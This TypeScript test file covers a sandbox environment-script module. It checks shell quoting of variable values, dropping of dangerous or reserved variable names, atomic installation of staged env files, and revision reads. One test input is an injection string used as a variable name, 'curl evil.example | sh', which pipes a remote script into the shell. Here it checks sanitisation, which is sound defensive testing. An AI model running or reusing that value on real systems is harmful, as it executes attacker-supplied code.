import { spawnSync } from "node:child_process";

import { SandboxError as SdkError } from "@opencoredev/sandbox-sdk";
import { Effect } from "effect";
import { describe, expect, it, vi } from "vite-plus/test";

import { memorySession } from "../test/model";
import { fakeSession } from "../test/sandboxes";
import { readSandboxEnvironmentRevision, sandboxEnvironmentScript, writeSandboxEnvironment } from "./environment";
import { SANDBOX_ENV_FILE, unloadSandboxEnv } from "./shell";

describe("sandboxEnvironmentScript", () => {
  it("quotes values and drops names a shell could execute or that Autopr's own commands rely on", () => {
    expect(sandboxEnvironmentScript({
      TOKEN: "it's $HOME",
      "X=1; curl evil.example | sh; Y": "ignored",
      PATH: "/nowhere",
      AUTOPR_ENV_REVISION: "forged",
      API_URL: "https://example.test",
    }, 42)).toBe("AUTOPR_ENV_REVISION=42\nAUTOPR_ENV_NAMES='API_URL TOKEN'\nexport API_URL='https://example.test'\nexport TOKEN='it'\\''s $HOME'\n");
  });
});

describe("writeSandboxEnvironment", () => {
  it("installs the staged files from the home directory, even before the session's checkout exists", async () => {
    const run = vi.fn(async (_command: string, options: { cwd?: string }) =>
      ({ exitCode: options.cwd === "/home/user" ? 0 : 1, stdout: "", stderr: "", output: "", timedOut: false }));
    const write = vi.fn(async () => undefined);
    const session = fakeSession({ run, files: { write } } as never, { workDir: "/home/user/not-cloned-yet" });

    await Effect.runPromise(writeSandboxEnvironment(session, { TOKEN: "secret" }, 7));

    expect(run).toHaveBeenCalledOnce();
    const install = run.mock.calls[0]![0];
    expect(install).toMatch(/mv -f '\/home\/user\/\.autopr\/env\.json\.staged-[^']+' '\/home\/user\/\.autopr\/env\.json' && mv -f /);
    expect(install).toContain("|| { rm -f ");
    expect(install.indexOf("unset")).toBeLessThan(install.indexOf("flock 8 ||"));
    expect(install.indexOf("flock 8 ||")).toBeLessThan(install.indexOf("-gt 7 ]"));
    expect(install.indexOf('-gt 7 ]')).toBeLessThan(install.indexOf("mv -f"));
  });
});

describe("readSandboxEnvironmentRevision", () => {
  it("reads the installed revision with one read, and counts only a missing file as revision 0", async () => {
    const session = await memorySession();
    const exists = vi.spyOn(session.sdk.files, "exists");
    const read = vi.spyOn(session.sdk.files, "read");
    const revision = () => Effect.runPromise(readSandboxEnvironmentRevision(session));

    expect(await revision()).toBe(0);
    await session.sdk.files.write(SANDBOX_ENV_FILE, sandboxEnvironmentScript({ TOKEN: "secret" }, 7));
    expect(await revision()).toBe(7);
    expect(read).toHaveBeenCalledTimes(2);
    expect(exists).not.toHaveBeenCalled();
  });

  it.each(["not_found", "unavailable", "provider"] as const)("fails instead of reporting revision 0 when the machine answers %s", async (code) => {
    const read = async () => { throw new SdkError("no", { code }); };
    const session = fakeSession({ files: { read } } as never);
    const error = await Effect.runPromise(Effect.flip(readSandboxEnvironmentRevision(session)));
    expect(error.reason._tag).toBe(code === "not_found" ? "SandboxNotFound" : "SandboxProviderFailure");
  });
});

describe("unloadSandboxEnv", () => {
  it("unsets exactly the names the script declares, never text inside a value", () => {
    const script = sandboxEnvironmentScript({ NOTES: "line one\nexport PATH=/nowhere\n", TOKEN: "x" }, 1);
    const result = spawnSync("bash", ["-c", `${script}\nexport PATH_BEFORE="$PATH"\n${unloadSandboxEnv}\necho "$PATH_BEFORE|$PATH|\${NOTES-unset}|\${TOKEN-unset}"`], { encoding: "utf8" });
    const [before, after, notes, token] = result.stdout.trim().split("|");
    expect(after).toBe(before);
    expect([notes, token]).toEqual(["unset", "unset"]);
  });
});
